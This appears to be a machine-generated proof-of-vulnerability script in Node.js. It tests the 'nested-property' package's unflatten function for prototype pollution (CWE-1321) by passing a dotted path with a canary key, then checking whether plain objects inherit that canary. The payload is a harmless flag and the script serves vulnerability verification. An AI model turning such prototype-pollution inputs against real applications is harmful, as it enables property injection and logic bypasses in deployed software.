// Deterministic PoV (PBT backend) for CWE-1321 — key='a', proto_pollution_dotpath.
// Rendered from the shrunk witness; no LLM, no random seed. Run: node pov.js
const mod = require("nested-property");
const target = mod["unflatten"];
try { target({}, "a._dt_pov_canary", true); } catch (e) {}
if (({})._dt_pov_canary === true) console.log("DELTAPOV_TRIGGERED");
else console.log("no_trigger");
